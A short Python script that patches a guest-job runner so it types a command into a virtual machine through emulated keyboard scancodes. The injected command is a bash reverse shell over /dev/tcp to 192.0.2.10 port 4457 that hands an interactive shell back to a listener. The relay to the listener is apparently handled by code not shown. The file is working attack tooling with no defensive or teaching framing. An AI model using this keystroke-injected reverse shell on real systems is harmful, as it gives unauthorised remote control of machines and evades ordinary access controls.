"""Create a separate slower relay after a successful scancode echo probe."""
from pathlib import Path
ROOT=Path(__file__).resolve().parent
old=(ROOT/'run-guest-job-v2.py').read_text(encoding='utf-8')
begin=old.index('    # The inspected target')
end=old.index('    conn,_=server.accept()',begin)
replacement='''    # Slow make/break events avoid the observed loss in keyboardputstring.
    codes=dict(zip('qwertyuiop',range(0x10,0x1a)))
    codes.update(dict(zip('asdfghjkl',range(0x1e,0x27))))
    codes.update(dict(zip('zxcvbnm',range(0x2c,0x33))))
    codes.update(dict(zip('1234567890',range(0x02,0x0c))))
    codes.update({' ':0x39,'/':0x35,'.':0x34,';':0x27,'-':0x0c})
    shifted={':':0x27,'<':0x33,'>':0x34,'&':0x08}
    command='exec 3<>/dev/tcp/192.0.2.10/4457; echo '+nonce+' >&3; bash <&3 >&3 2>&3; exec 3<&-'
    for char in command:
        shift=char in shifted
        code=shifted[char] if shift else codes[char]
        keyboard('keyboardputscancode',*(['2a'] if shift else []),format(code,'02x'))
        time.sleep(.1)
        keyboard('keyboardputscancode',format(code+0x80,'02x'),*(['aa'] if shift else []))
        time.sleep(.1)
    keyboard('keyboardputscancode','1c');time.sleep(.1);keyboard('keyboardputscancode','9c')
'''
new=old[:begin]+replacement+old[end:]
new=new.replace("job.stem+'-relay-v2-output.txt'","job.stem+'-relay-v3-output.txt'",1)
compile(new,'run-guest-job-v3.py','exec')
out=ROOT/'run-guest-job-v3.py'
with out.open('x',encoding='utf-8',newline='\n') as f:f.write(new)
assert out.read_text(encoding='utf-8')==new
print(out.name)
